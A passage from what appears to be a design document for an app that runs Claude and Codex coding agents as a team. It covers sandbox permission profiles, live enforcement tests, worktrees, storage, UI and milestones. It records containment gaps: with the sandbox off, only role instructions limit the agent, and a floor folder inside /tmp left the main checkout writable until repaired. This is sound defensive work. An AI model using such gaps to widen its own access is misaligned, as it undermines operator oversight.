- **Sandbox off: "Never", or "Automatic" with a sandbox that does not work (option B, as in M1 to M3).** Each Codex session starts with `-a on-request -s danger-full-access`. The CLI does not enforce `read-only` or `edit-in-worktree`; only the role instructions limit the agent. A "read-only" Codex CEO or Project Manager can write in the main checkout. This is the reason: the Codex sandbox does not work on this machine (PROBED): `bwrap` fails with `setting up uid map: Permission denied`, because Ubuntu 24.04 blocks unprivileged user namespaces (`kernel.apparmor_restrict_unprivileged_userns` = 1). With the sandbox on, each shell command fails and then asks for approval.
- **Sandbox on: "Always", or "Automatic" with a sandbox that works (option A, built and tested live on 2026-11-21; PROBED, evidence in `/tmp/agent-tower-review/sandbox/`).** The operator first added an AppArmor profile that lets `/usr/bin/bwrap` use user namespaces (one `sudo` step; **done on 2026-11-21**, the app cannot do it). The app has the command `codex_sandbox_probe` (it runs `bwrap --unshare-user --ro-bind / / true` in the PATH and environment of a session, 5 s at most), and the server refuses to choose "Always" unless the probe says `works`. Then the CLI enforces the policy, and an action outside it asks the operator (`PermissionRequest`, status `question`).

**A stored "Always" must work now (found by a review in the real app, 2026-11-21).** The setting is stored, so it survives a restart, and a system update can break `bwrap` (the AppArmor profile is gone, or the program is removed). The first build then showed the switch on and enabled, and each Codex command failed. Now the app runs the probe at each start of a Codex session in the states "Automatic" and "Always" (a `works` result counts for 60 s, a failure is probed again at the next start). In "Always", if the probe does not say `works`, the start is refused with `SANDBOX_DOWN: <Name> did not start: the Codex sandbox does not work on this machine now (<detail>). The setting "Codex sandbox" is "Always". ...` (the fact that matters comes first; wording of 2026-11-21) (the operator, a resume, "Resume the last team", and a start by an employee through `employee_start`, `send` or `task_assign`). In "Always" the app does not fall back to full access, because a silent fall back would give an employee more rights than the operator chose. In "Automatic" the operator chose the fall back (decision of 2026-11-21), and it is not silent: the app sends one information notice (`sandbox_auto_off`) in each run of the app, with the button "Open Settings", and the line "In effect now" in Settings says it. A Claude employee and the setup session are not affected. The app never changes the stored value: the operator turns the switch off in Settings, which is always allowed. The section "Codex sandbox" has one control with three choices (Automatic, Always, Never) and a line "In effect now"; a refusal in "Always" gives a toast with the button "Open Settings". The tools and the team resume send one `sandbox_down` notice in each 60 s. See `docs/ipc-final.md`.

Exact flags with the switch on (`crates/core/src/adapter/codex.rs`). `<floor>` is the working folder of the session, which is the floor folder (the session runs in the main checkout, 4.8). Each `-c` value is TOML.

| Policy | Flags after `-a on-request` |
|---|---|
| `read_only` | `-c default_permissions="agent_tower"`, `-c permissions.agent_tower.extends=":read-only"`, `-c permissions.agent_tower.filesystem={"<floor>/.swarm/reports"="write"}` |
| `edit_in_worktree`, git floor with worktrees | the same three, with `filesystem={"<floor>"="read","<floor>/.swarm/reports"="write","<floor>/.swarm/worktrees"="write",":slash_tmp"="write",":tmpdir"="write"}`. The entry `"<floor>"="read"` keeps the main checkout read-only also when the floor is inside `/tmp` or `$TMPDIR` (see below) |
| `edit_in_worktree`, no git repository | `-c default_permissions="agent_tower"`, `-c permissions.agent_tower.extends=":workspace"`, `-c permissions.agent_tower.filesystem={"<floor>/.swarm/floor.toml"="read","<floor>/.swarm/employees"="read","<floor>/.swarm/assets"="read","<floor>/.swarm/state"="read"}` (the floor folder is the workspace, as Claude gets `acceptEdits` there; the app files are read-only, as the Claude deny rules make them) |
| `ask_always` | refused, as before (see below) |

**Live test of the default "Automatic" with real Codex (PROBED 2026-11-21; evidence in `/tmp/agent-tower-review/sandbox2/live/`: `result.json`, `db.json`, `floor.db.sql`, the terminal logs `pm-*.txt` and `eng-*.txt`, the screenshots `00` to `08`, and `timeline.txt`).** The real app was built from the new code, with a fresh config that had no `[codex]` key, a git floor, and two Codex employees (`gpt-6-luna`, low effort): a read-only Project Manager and an `edit-in-worktree` Engineer. The `claude` program was a stand-in. Two Codex sessions started in all.
1. *Automatic is in effect.* `settings_get` gave `codexSandboxMode: "auto"`, `codexSandboxEffective: "on"`, `codexSandbox: true`. The section in Settings showed "In effect now: the sandbox is on." with "Automatic" chosen. `cmdline-pm-start.txt` has `-a on-request` and `-c default_permissions="agent_tower"` (the profile flags), and `cmdline-eng-start.txt` has them too. The config file kept no `[codex]` key.
2. *A message between two Codex employees through the Stop hook, with the sandbox on.* The operator pasted one line to the Project Manager while the Engineer ran a job of six `sleep 8` steps. The `messages` row 1 (pm to eng) was created at 306701 ms and had `delivered_at` 363652 ms, inside the working time of the Engineer (`working` at 296733, `idle` at 369335). The terminal of the Engineer shows the hook text "Messages from your team arrived while you worked ...". The Engineer said QUINCE and sent the answer "QUINCE DONE" (row 2, delivered to the Project Manager 4 ms after it was created). The job file `/tmp/sbx2-eng/log.txt` has the six steps, so a write in `/tmp` works in the sandbox.
3. *The answer "yes" to a Codex permission question.* The Project Manager (read-only) was asked to create `approve.txt` in the project folder. The sandbox blocked it, and Codex asked "Would you like to run the following command?" The status became `question`, the strip and the tab were amber (`05-question-*.png`). `pty_write` of `1` ("Yes, proceed") was enough (no Enter needed). The status went `question`, `working`, `idle` (status events 419882, 422609, 423756 ms). The file `approve.txt` has `YES`, and the strip and the amber tab cleared (`06-after-answer-*.png`). The terminal shows "You approved codex to run printf 'YES\n' > approve.txt this time".
4. *Network access is blocked.* The Engineer ran `curl -sS -m 5 https://example.com -o /dev/null; echo "exit=$?"` and reported `curl: (6) Could not resolve host: example.com` and `exit=6`. So the text in Settings ("no network access") is true; the failure is a DNS failure, not a time-out.
Finding, REPAIRED on 2026-11-21 (see 4.5, "Answers and exchanges"): the two employees sent "QUINCE DONE" to each other 24 times (the rows 2 to 24 of `messages`), because each delivered message ended with the line `Answer with the tool send(to="...", ...).` and the Project Manager sent the answer back. The models stopped it by themselves ("This repeats the prior message"). The app had no limit on a chain of messages between two employees. The line now says to answer only a message that gives work or asks a question, and the app refuses the 9th plain message between two employees in 5 minutes.

The hook program, the trust flags (`projects={...}`), the MCP flags, the instructions, the model and the effort do not change. With the sandbox off (also "Automatic" with a sandbox that does not work) the argument vector is byte for byte the old one (`crates/core/tests/adapter_snapshot.rs` and `adapter_codex_sandbox.rs`).

Why a permission profile and not `-s workspace-write` with `writable_roots` for a git floor: `workspace-write` always makes the working folder writable. PROBED with `codex debug prompt-input -a on-request -s workspace-write` (Codex 0.171.0): the rendered file system has `<entry access="write"><path>/tmp/sbx-cwd</path>` for the working folder, and `/tmp` and `$TMPDIR` too, with `read` entries for `.git`, `.agents`, `.codex` and `.aws` inside it. The session runs in the main checkout, so that mode would leave the main checkout writable. The profile has no entry for the working folder, so the main checkout is read-only. The profile must extend `:read-only`: a profile with no `extends` made `codex debug prompt-input` fail with `failed to load AGENTS.md instructions ... fs sandbox helper failed ... bwr...` (the file system had no read root).

**Sources of each flag** (a `NOT TRACED` label means that nothing was run or read for it):
- `-a, --ask-for-approval`: `codex --help` (0.171.0): "`on-request`: The model decides when to ask the user for approval", "`never`: Never ask for user approval Execution failures are immediately returned to the model". Only these two values are in the help.
- `-s, --sandbox`: `codex --help`: "Select the sandbox policy to use when executing model-generated shell commands [possible values: read-only, workspace-write, danger-full-access]".
- `-c default_permissions`, `permissions.<name>.extends`, `permissions.<name>.filesystem.<path>`: the Codex config reference (`learn.chatgpt.com/docs/config-file/config-reference`, read on 2026-11-21 with a web fetch; the CLI has no config documentation installed, and `~/.codex` has none): `default_permissions`: "Name of the default permissions profile to apply to sandboxed tool calls." "Built-ins are `:read-only`, `:workspace`, and `:danger-full-access`;" "Don't combine with `sandbox_mode` or `[sandbox_workspace_write]`." `extends`: "Optional parent profile applied before this named profile." `filesystem.<path-or-glob>`: values `"read" | "write" | "deny"`. The Permissions page says: "Beta. Permission profiles are under active development and may change." "More specific entries override broader entries." The tokens `:slash_tmp` ("The `/tmp` folder, if it exists") and `:tmpdir` ("The `$TMPDIR` location, when one is available") are on the same page. The quotes come from a fetch tool that summarizes pages, so they are not checked word by word. **The flags are checked by the CLI itself**: `codex debug prompt-input` (it starts no model) renders the sandbox that Codex would use. For each of the three cases above it renders the entries that the table says (`crates/core/tests/adapter_codex_sandbox.rs`, last test, runs the real `codex` with a Codex home of its own). A wrong key gives an error: `sandbox_mode="bogus"` gives "unknown variant ... expected one of `read-only`, `workspace-write`, `danger-full-access`".
- A floor that is not a git repository: `:workspace` is the parent of the profile. `codex debug prompt-input` renders the working folder, `:slash_tmp` and `:tmpdir` as `write` and `:root` as `read` (the first build used `-s workspace-write`, which renders the same). The four `read` entries come from the live tests with `codex sandbox` (`instr/instr-C1-no-git-profile.txt`).

**What each policy gets** (rendered by `codex debug prompt-input`; PROBED live on 2026-11-21 with real Codex sessions, `gpt-6-luna`, low effort; evidence `s1`, `s1b`, `s2-first-run`, `s2b`, `s3` and `instr` in `/tmp/agent-tower-review/sandbox/`):
- `read_only`: `:root` is `read`; the only `write` entry is `<floor>/.swarm/reports`. PROBED live (`s1/result.json`: `probe.txt` was not made, `.swarm/reports/probe.md` has `YES`, no question). The employee still writes its report. Codex has no "read-only plus a writable folder" mode, so the profile (a read-only profile with one writable path) is used, and `-s read-only` is not.
- `edit_in_worktree` in a git floor: `write` for `.swarm/reports`, `.swarm/worktrees`, `/tmp` and `$TMPDIR`. The main checkout is not writable. PROBED live (`s2b/result.json`: `plum.txt` written in the worktree, `main.txt` in the main checkout gave `Read-only file system`, the report was written, no question). The app makes the two folders before it starts the session (a missing folder in an entry is no problem for Codex: PROBED with `codex sandbox`, `instr/`). The protected files under `.swarm/` (`floor.toml`, `employees/**`, and the others) are read-only there, because only two sub-folders of `.swarm/` are writable.
- `edit_in_worktree` with no git repository: the floor folder is writable (PROBED live, `s3/result.json`: `inside.txt` written with no question; a file outside, `/var/tmp/...`, blocked). `-s workspace-write` left `.swarm/floor.toml`, `.swarm/employees`, `.swarm/assets` and `.swarm/state` writable (PROBED with `codex sandbox`, `instr/instr-C0-no-git-as-built.txt`), unlike Claude (deny rules). So the case is now a profile that extends `:workspace` and makes those four paths `read` (PROBED live in `s3`: the append to `floor.toml` and the file in `employees/` were blocked, and `floor.toml` was unchanged).
- A floor folder inside `/tmp` or `$TMPDIR` (found on 2026-11-21 in the first run of `s2`): `:slash_tmp` and `:tmpdir` are `write`, so the whole main checkout was writable and Codex wrote `main.txt` there (`s2-first-run/result.json`, `instr/instr-edit-in-worktree-floor-in-tmp.txt`). The entry `"<floor>"="read"` repairs this: a more specific entry wins (PROBED in `s2b`, `instr/instr-B-floor-in-tmp-with-floor-read.txt`; test `the_real_codex_blocks_a_write_in_the_floor_that_is_inside_tmp`, red before the repair). A floor outside `/tmp` was already read-only (`instr/instr-A-floor-in-var-tmp.txt`).
- Network for commands: off by default in each case (the rendered text says "Network access is restricted."). To turn it on later (NOT built): add `-c permissions.agent_tower.network.enabled=true` for the profile cases (PROBED: the rendered text then says "Network access is enabled"), and `-c sandbox_workspace_write.network_access=true` for `workspace-write` (config reference: "Allow outbound network access inside the workspace-write sandbox"; PROBED: the rendered text then says "Network access is enabled"). The profile key `network.enabled` is documented as "Enable network access for commands in this permission profile."
- `ask_always` stays refused for Codex. `-a` has only `on-request` and `never`. `approval_policy = "untrusted"` ends with `approval_policy = "untrusted" is no longer supported; remove this setting` (PROBED with `codex debug prompt-input -c`). The config reference lists `on-failure` as deprecated (PROBED: `codex debug prompt-input -c 'approval_policy="on-failure"'` gives no error; what it does at run time is NOT TRACED), and `granular` (`approval_policy = { granular = { ... } }`) only chooses which prompt categories may show, not "ask before each action". So Codex still has no mode that asks before each action.

**MCP server of the app.** The MCP client is the Codex process itself. The Permissions page says "Local and remote MCP servers use their own process or transport", and the network section says the domain rules do not restrict "MCP server connections". PROBED live on 2026-11-21 (`s1/pm-6f37bfff.txt`: "Called tower.org_chart"): with the sandbox on, `tower.org_chart` answered, and `tower.task_update` worked in `s2b`. The MCP tools are not limited by the sandbox.

**Hooks.** The hooks page does not say if a hook command runs inside or outside the sandbox. PROBED live on 2026-11-21: with the sandbox on (`read_only` profile, `edit_in_worktree` profile, and the `:workspace` profile), `tower-hook` reached the app socket, and the app got the status events `starting`, `working` and `idle` (`s1/db.json`, `s2b/db.json`, `s3/db.json`), and `question` for a permission question (`s1b/db.json`, `PermissionRequest` hook). The `idle` event comes from the Stop hook. NOT TRACED: the delivery of a team message through the feedback of the Stop hook while the sandbox is on (no test had a message that arrived during a turn; the messages of `s2b` were delivered at the start and at idle).

**`bwrap` that Codex uses.** The CLI binary has the text "no system bwrap was found on PATH and no bundled codex-resources/bwrap binary was found next to the Codex executable". So it looks for `bwrap` in the PATH first, and then for its own copy. The own copy of this machine (`.../codex-linux-x64/vendor/x86_64-unknown-linux-musl/codex-resources/bwrap`) fails with the same `setting up uid map: Permission denied` (PROBED with the same command as the probe). It is at another path, so an AppArmor profile for `/usr/bin/bwrap` does not cover it. PROBED on 2026-11-21 with `strace -f -e trace=execve` on `codex sandbox` (`step0/strace-sandbox.txt`): when both exist, the CLI runs `/usr/bin/bwrap` (first `/usr/bin/bwrap --help`, then the real `bwrap --as-pid-1 ... --ro-bind / / ...`), and it never runs the bundled copy. The bundled copy is only for a machine with no `bwrap` in the PATH. The probe tests the `bwrap` of the PATH, so it tests the right one; the live sessions worked with the same PATH.

**Texts.** The employee instructions (`codex_permission_instructions` in `crates/core/src/app/bus.rs`) say that the CLI enforces the policy and asks the operator (sandbox in effect, with the real paths), or that only the instructions limit the employee (sandbox not in effect). They follow the EFFECTIVE state of that start (`StartContext::codex_sandbox`), so "Automatic" with a failing probe gives the second text. `floor_init.md` says both, with "if the Codex sandbox is in effect". Codex adds its own text to the prompt: for a profile it says "`sandbox_mode` is `workspace-write`: ... editing files in `cwd` and `writable_roots`" (PROBED). That text is wrong for the profile, so the model can try to write in the main checkout, get a sandbox error, and ask for approval. The app instructions say the main checkout is read-only. PROBED live: with the plain prompt (`s1`) the model tried the write, saw that the project folder is read-only, and reported it with no question. When the prompt said "if the sandbox blocks it, ask me for approval to run it outside the sandbox" (`s1b`), the model asked for approval (see the next paragraph). Whether a model asks for approval on its own, with no such order in the prompt: NOT TRACED (it did not in `s1`, `s2b` and `s3`).

**The permission question (PROBED live on 2026-11-21, `s1b`).** Codex asked "Would you like to run the following command? ... python -c ... Path('probe.txt').write_text('NO')" with the options "1. Yes, proceed (y)", "2. Yes, and don't ask again for commands that start with ...  (p)", "3. No, and tell Codex what to do differently (esc)" (`s1b/question-log.txt`, screenshot `s1b/2-question-screen.png`). The app status went to `question`, the top strip said "Maya (Project Manager) asks a question" with the button "Open" (amber), the tab was amber with "ASKS", and the character showed `?` (`s1b/result.json`, `question_dom`). The operator answered `esc` (option 3) through `pty_write`: the status went to `idle` (Codex stopped the turn: "Conversation interrupted"), the strip and the amber tab went away, and `probe.txt` was not made. Answers 1 and 2 were not tried (NOT TRACED).

**Git in a worktree.** The `.git` file of a task worktree points to the main repository, and the main `.git` is read-only in the profile. PROBED live (`s2b`) and with `codex sandbox` (`instr/instr-A-floor-in-var-tmp.txt`): in the worktree `git status` and `git diff` work (exit 0); `git add` and `git commit` fail with `Unable to create '<floor>/.git/worktrees/T-1/index.lock': Read-only file system` (exit 128). The app commits for the employee at review (commit `T-1: Plum file` made by the app in `s2b`), and the button "Merge into main" merged the branch, removed the worktree and the branch, and set the task to `done`. This is expected.

| Option | Result |
|---|---|
| A. The operator adds an AppArmor profile that lets `bwrap` use user namespaces (one `sudo` step, **done on 2026-11-21**) | Built; since the decision of 2026-11-21 it is the default when the probe says `works` ("Automatic"). PROBED live on 2026-11-21: with the profile and the switch on, the Codex sandbox enforces `read_only`, `edit_in_worktree` (git floor and no git) as the table above says, and the hooks, the MCP tools, the permission question, resume, the app commit and the merge work |
| B. Codex runs with `-s danger-full-access -a on-request` | Used for "Never", and for "Automatic" when the sandbox does not work. The CLI does not enforce the policy; only the role instructions limit the agent. A "read-only" Codex CEO or Project Manager can write in the main checkout |

### 4.8 Worktrees (D4)

Changed by V1.0 (section 12): the creator of a task chooses `own`, `parent` or `none` (12.3), and the worktrees of a project are in `.swarm/projects/<slug>/worktrees/` (12.2).

Changed in M3 (2026-11-21). The first draft let the session of an employee run in its worktree. A session cannot change its folder, and one employee has one session. So the session stays in the main checkout, and the worktree is inside the floor folder, where the session can reach it.

- When a task is assigned to an employee with the policy `edit_in_worktree`, and the floor folder is the top of a git repository that has a commit, and the main checkout is on a branch, the app creates a worktree and a branch `task/<id>-<slug>` at `task_assign`, before it sends the task message. The folder is `{CWD}/.swarm/worktrees/<task-id>/`. The base is the branch that the main checkout has at that moment. The app stores the branch, the base branch, the base commit and the worktree folder in the task. The slug uses `[a-z0-9-]` only (at most 40 characters). A task that is given again keeps its worktree.
- The task message tells the employee: the absolute worktree path, the branch, "make all your changes inside this folder, never in the main checkout", "do not commit, the app commits for you", and the absolute path of the report file in the reports folder of the MAIN checkout.
- A floor that is not a git repository, that has no commit, that is a subfolder of a repository, or that has a detached HEAD gets no worktree. The task works as in M2: the message says that the employee edits the project folder directly, and `task_merge` says that there is nothing to merge and sets `done`. An employee with `read_only` or `ask_always` gets no worktree.
- When the task goes to `review`, the app commits the worktree (`git add -A`, `git commit`, message `<task-id>: <title>` and a line `By: <Name> (<Role>)`). If the repository has no user, the commit gets the name and an e-mail of the employee; else it keeps the identity of the operator. No change: no commit, and the note of the status event says so. The same snapshot runs before a merge. The Project Manager can read the diff with `task_diff` and the report file.
- The `pm`, the `ceo` and the operator decide the merge. `task_merge(task)` needs the status `review` or `blocked`. The app runs git, so the Project Manager keeps its `read_only` policy. Steps: (a) commit the worktree; (b) the main checkout must be on the base branch of the task, else the task is `blocked` with the reason; (c) `git status --porcelain --untracked-files=no` must show no change outside `.swarm/`, else `blocked` with the reason; (d) `git merge --no-ff --no-edit`, and on a conflict `git merge --abort`, status `blocked`, and the answer lists the files; (e) on success, status `done`, `git worktree remove`, `git branch -d`. The app never uses `--force`, `reset`, `checkout` in the main checkout, or `push`.
- The result goes to the caller (the tool answer), to the assignee and the assigner (a task message that waits when the receiver has no live session), and to the UI (`tasks-changed`, and a toast for `blocked`). The Project Manager assigns a conflict to an engineer.
- `task_diff(task)`: any employee of the floor. It returns `git diff --stat` and the patch of `<base commit>...<branch>`, cut at 60000 bytes with a note. For a task with no worktree it says so.
- The operator command `task_discard` removes the worktree (`git worktree remove --force`, on the task worktree only) and the branch (`git branch -D`, on the task branch only) of a task that is not `done`, and sets the status `blocked` with the note "discarded by the operator". The UI asks for a confirmation.
- Each git command of the app runs in an explicit folder, with `-c core.hooksPath=/dev/null` where a hook of the repository could run (a hook of the operator does not run for an app action), with a time limit, and with a fixed list of arguments. No task title becomes an argument that starts with `-`.
- The worktree has its own copy of each tracked file, `.swarm/employees/` too when the project tracks it. A change of that copy is a change of the task branch. Its merge is the decision of the `pm` and of the operator (see the probe in 4.7).
- All sessions run in the main checkout, read-only employees too.

### 4.9 Persistence

Changed by V1.0 (section 12.2): the sessions, messages, tasks, reports and worktrees of a floor move into its projects, `.swarm/projects/<slug>/`. The tree below is the layout of V0.

Each floor keeps its data in its own folder. The app keeps only the list of floor paths, and the settings that an agent of a floor must not change, in its own config folder. Changed 2026-11-21: the settings are the program paths, the logo key, the model names, and the rules of each floor for commands with no question (table `[floor_permissions]` of `programs.toml`, see 4.7).

```
{CWD}/.swarm/
    floor.toml            version, floor name, defaults (shareable)
    employees/
        ceo.md            one file for each employee: front matter (role, name, manager, CLI,
        pm.md             model, effort, policy) and the role text (shareable)
        ...
    assets/               logo, office image, employee icons (shareable)
    reports/              report files of tasks (4.10)
    state/                local only, never shared
        floor.db          SQLite: sessions (with CLI session IDs), tasks, task events,
                          messages, status events
        logs/             PTY output of each session, with a size limit and rotation
    worktrees/            one git worktree for each task in progress (4.8)
    .gitignore            ignores state/, worktrees/ (and reports/ by default)
```

- **Tasks are in SQLite** (`state/floor.db`), one file for each floor. Tables: `tasks`, `task_events`
  (each status change, assignment and comment, with time and author), `messages`, `sessions`, `status_events`.
  The file moves with the project folder. A person can query it with the `sqlite3` tool, and agents query it with `task_list(filter)`.
  The schema has a version number, and the app migrates an older file on import.
- The shareable part can go into git. Thus a second machine, or a second person, imports the same company.
- `state/` holds no secrets, but it is local. API keys are never in `.swarm/`. They are in the app config folder.
- Task worktrees are in `{CWD}/.swarm/worktrees/<task>/`, and git ignores that folder. Claude shows no trust dialog in a worktree at this location (PROBED at the repair check). Not traced (item N15): Claude can also load the `CLAUDE.md` of the main checkout from a parent folder, and a test runner that does not read `.gitignore` can collect the worktree copies.
  Sessions in a worktree get the absolute path of the main `.swarm/reports/`.

After an app restart, all employees and tasks are there. Sessions show as `stopped` and can be continued.
Changed in M3 (2026-11-21): before it kills the sessions at the close, the app stores the employees that had a live session (table `resume_marks` of `floor.db`). A manual stop of a session takes its employee out of the list. The office header shows the button "Resume the last team (N)" when the list is not empty. A click resumes each employee in order, managers first, with a pause of 2 s between two starts, in the background; the button shows the progress, and a start that fails shows as a toast and does not stop the others. Nothing resumes at the start of the app, because each start costs tokens. The contract is in `docs/ipc-m3.md`.

Transcript: the app records the PTY output of each session. It also stores the path of the CLI
transcript file (`~/.claude/projects/...jsonl` VERIFIED location, internal format; `~/.codex/sessions/...` VERIFIED location).

### 4.10 Reports

A manager does not read the transcript of a report. It gets messages, task notes and a report file.

- Each floor has a reports folder: `{CWD}/.swarm/reports/`. Git ignores it by default, so reports are not merged into the code.
- When an employee completes a task, it writes its report to `{CWD}/.swarm/reports/<task-id>.md`: what it did, what it verified, what it did not do, and open questions.
- The employee gives the path in `task_update(..., report)` and in its message to the manager. The message is short and refers to the file. It does not copy the content.
- The role instructions contain this rule and the folder path.
- Each session gets access to the reports folder (Claude: `--add-dir`, flag seen in `claude --help`; Codex with the sandbox switch on: the profile gives `write` for the reports folder, PROBED on 2026-11-21, item N10).

## 5. Screen

This section is the screen of V0. From milestone V1-M1, the screen is a layout that the operator can change (section 11.4). The parts of this section stay, as panels. The exact screens of V1.0 are in `docs/design/v1-layout-mods-theme.md`.

```
+-----------+--------------------------------------+-----------+
|           |  OFFICE of the selected floor        |           |
| BUILDING  |  (generated layout, employee icons,  |  TASK     |
|           |   name, status, animation)           |  BOARD    |
| floor 3   +--------------------------------------+  of the   |
| floor 2 * |  [CEO] [PM Maya] [Eng Sam]   <- tabs |  floor    |
| floor 1   +--------------------------------------+           |
|           |  TERMINAL of the active tab          |           |
+-----------+--------------------------------------+-----------+
```

- **Building (left):** one floor for each project. The facade of a floor shows the project logo. A click selects the floor. A small badge shows floors with a `question`.
- **Office (right, top):** the office image of the floor with one icon for each employee. Each icon shows the name, the status and an animation for the status. A click on an icon opens its tab. If the employee has no session, the click offers "start".
- **Tabs (right, middle):** one thin tab for each live session of the floor, with a status dot.
- **Terminal (right, bottom):** the PTY of the active tab. Full keyboard input.
- **Board (right column):** the tasks of the selected floor, in groups by status, with the assigned employee. A click on a task shows its notes and its report file. The operator can close the column to give the terminal more width.
- **Style:** pixel-art office, inspired by Herdr and the Pixel HQ mod of the operator.

Images: the app calls the OpenAI image API (`gpt-image-2.6-flare` is the model that the key of the operator has)
to make the floor logo, the office layout and the employee icons. Images are made one time and stored.
Animations are done by the app (sprite states or CSS effects on a still icon), not by the image model.
The app works with placeholder images when there is no API key.

## 6. Architecture

| Part | Choice | Reason |
|---|---|---|
| Shell | Tauri 2: Rust core, web UI | Rust for the core; the web side gives a mature terminal widget and easy animation |
| Terminal widget | xterm.js | Standard, complete terminal emulation |
| PTY | `portable-pty` crate | Cross-platform PTY in Rust |
| Async | `tokio` | Processes, sockets, timers |
| Database | SQLite (`rusqlite` or `sqlx`) | One file, no server |
| MCP server | `rmcp` crate (official Rust MCP SDK), NOT TRACED fit | Inside the core process |
| Hook receiver | Local Unix socket or localhost HTTP in the core | Gets status events from CLI hooks |
| Git | `git` command-line calls | Worktrees and merges |
| Layout host (V1.0) | A hand-written tree in the UI, with one overlay layer for the content of the leaves. Our JSON is the state | PROBED (P4, section 8): a docking library adds 90 KB gzip and gives no more; a move of a frame node in the DOM reloads the frame |
| Mod isolation (V1.0) | A sandboxed `<iframe>` from a custom URI scheme, and a broker in the main window | PROBED (P1, section 8). The frame has no Tauri object. One control protects the commands: the invoke key (11.6) |
| Mod API (V1.0) | One JS object `tower` in the frame, over `postMessage`. Contract: `docs/ipc-mods.md` | The core stays the only authority. No second external protocol next to the MCP server |
| File watcher (V1.0) | `notify` crate on the user folder | PROBED (P3, section 8): about 100 ms from a save to the event |

Core modules (Rust):

```
core/
    registry     floors, employees, roles, hierarchy rules
    sessions     PTY spawn, resume, stop, input injection, output record
    adapters/    one for each CLI: start arguments, hooks setup, status mapping, resume
        claude
        codex
    status       state machine for each session, from hook events and PTY activity
    bus          message queues, delivery rules, loop limit
    tasks        board, task events
    mcp          the MCP server, tools, identity check
    worktrees    create, merge, clean
    images       image generation and cache
    store        SQLite
ui/              web front end: building, office, tabs, terminal, board
```

Adapter interface (one implementation for each CLI):

```rust
trait CliAdapter {
    fn start_command(&self, emp: &Employee, ctx: &StartContext) -> CommandSpec;
    fn resume_command(&self, emp: &Employee, cli_session_id: &str, ctx: &StartContext) -> CommandSpec;
    fn map_event(&self, raw: &HookEvent) -> Option<StatusChange>;
    fn inject_message(&self, pty: &mut PtyWriter, text: &str) -> Result<()>;
    fn cli_session_id(&self, ctx: &SessionContext) -> Option<String>;
}
```

A new CLI (GLM, DeepSeek, ...) is a new adapter. With no hooks, it uses the PTY activity fallback.

## 7. Milestones

Each milestone ends with an app that a person can use for more than the one before.

| # | Name | Result | Proof |
|---|---|---|---|
| M0 | Probes | Done for most items at gate 1 (section 8). The scripts in `probes/` stay as the check to run after each CLI update. The items that stay open are closed at the start of the milestone that needs them. | Each probe prints output that a person can compare |
| M1 | Terminals | App window. One floor. Add employees by hand. Start Claude and Codex sessions in tabs with a real terminal. The start rules of 4.2 (clean environment, session ID, dialogs, hook trust). The full status state machine of 4.3. The write lock and the draft flag of 4.5. | The operator runs two sessions and sees correct `working` / `idle` / `question`, also after an Esc interrupt and with a permission prompt |
| M2 | Bus and board | `.swarm/` folder: import, and setup by a setup agent with the floor-init skill. MCP server with messages, tasks and people tools. Role instructions. Delivery by Stop hook and by paste. CEO and Project Manager roles. Report files. | The operator gives the CEO a small feature. The PM makes tasks, an engineer does one, the result comes back with no copy by hand |
| M3 | Worktrees and policies | Decision O7 applied. Worktree for each task, `task_merge`, permission policy for each role, loop limit | Two engineers work at the same time on one repository with no collision |
| M4 | Building and office | Building view, office view, generated logo, layout and icons, status animations, board column | The screen of section 5 is complete |
| M5 | More | Other CLIs, cost view, manager approvals | Later |

Placeholder art is used in M1 to M3. The visual work (M4) can move earlier if the operator wants it.

V0 is closed, except for bug fixes (operator, 2026-11-23). The milestones of V1.0 have the prefix "V1-", so that they are not confused with M1 to M5 above. Their content, acceptance tests and proofs are in section 11.9.

| # | Name | Result |
|---|---|---|
| V1-M0 | Work model (added 2026-11-24, section 12) | Projects in a floor, the worktree choice of a task, the message hold, the CLI and model data (V1-M0a). Delivery during a turn, the Efficiency Officer, the Floor Manager, the question queue (V1-M0b) |
| V1-M1 | Layout | The layout host with the built-in panels, the app bar, the edit mode, named layouts, reset. The new default layout, with the agent list and the team activity in the left column |
| V1-M2 | Themes | The `--tower-*` tokens, theme files, `user.css`, live reload, safe mode |
| V1-M3 | Mods, read-only | The frame loader, SDK v1 with `floor:read`, `AGENTS.md`, `check`, the watcher for mods, the review dialog, the Mods window |
| V1-M4 | Mods that act | `tasks:write`, `sessions:control`, `attention:write`, `floor:control`, `net:<host>`. Packages with a layout, mods and a theme |

## 8. Probe results (gate 1) and open items

| # | Item | Result |
|---|---|---|
| N1 | Type a message into the Claude TUI and the Codex TUI through a PTY | WORKS with bracketed paste in one write. Dangerous in a permission dialog (4.5) |
| N2 | Claude hook payloads with `--settings` | WORKS. `PermissionRequest` is the permission signal (4.3) |
| N3 | Codex signals for turn start, turn end, approval | WORKS with hooks, after a one-time trust step (4.2). `notify` and OSC 9 as fallback |
| N4 | Codex MCP server for one session with a token | WORKS with HTTP (4.4). Codex stdio MCP: NOT TRACED, not necessary |
| N5 | Codex instructions for one session | WORKS: `developer_instructions` (4.6) |
| N6 | Codex approval and sandbox settings | DOES NOT WORK with the sandbox off ("Never", or "Automatic" with a sandbox that does not work). Decision O7 (4.7). Update 2026-11-21 (PROBED live, `/tmp/agent-tower-review/sandbox/`): after the operator added the AppArmor profile, the sandbox works with the switch on: the flags of option A are accepted by Codex 0.171.0, `bwrap` of the PATH is used, the policies are enforced, and a real permission question reached the app. NOT TRACED: a model that asks on its own; the answers 1 and 2 of the question |
| N7 | CLI session ID of a live session | WORKS (4.2). Resume keeps the context in both CLIs |
| N8 | `rmcp` crate as the MCP server | CLOSED in M2a: plan B. A hand-written HTTP endpoint (`crates/core/src/app/mcp.rs`, std `TcpListener` and threads, JSON answers) works with both CLIs in the live test. No `rmcp`, no async runtime |
| N9 | Long blocking `wait` | WORKS up to about 60 s in Claude. `wait` is limited to 50 s (4.4) |
| N10 | Codex access to the reports folder outside a worktree | PROBED on 2026-11-21 with the switch on: the profile gives `write` for `.swarm/reports`, and a `read_only` and an `edit_in_worktree` Codex employee wrote their report there with no question (`s1/result.json`, `s2b/reports/T-1.md`). With the switch off, Codex has full access (as before) |
| N11 | How `question` ends when the operator denies a prompt, both CLIs. Claude Ctrl-C and the 2 s quiet rule | PROBED at step 0 (4.3). Evidence in `probes/step0/` |
| N12 | Claude permission mode and tool rules for `read_only` and `edit_in_worktree` | CLOSED in M3 (2026-11-21), PROBED with six `claude -p --model haiku` calls (4.7) |
| N13 | First message as the `[PROMPT]` argument when a startup dialog shows. Codex `check_for_update_on_startup=false` | WORKS, PROBED at step 0 (4.2). Not traced: Codex without `--no-daemon`, and the Codex option "Continue without trusting" hooks |
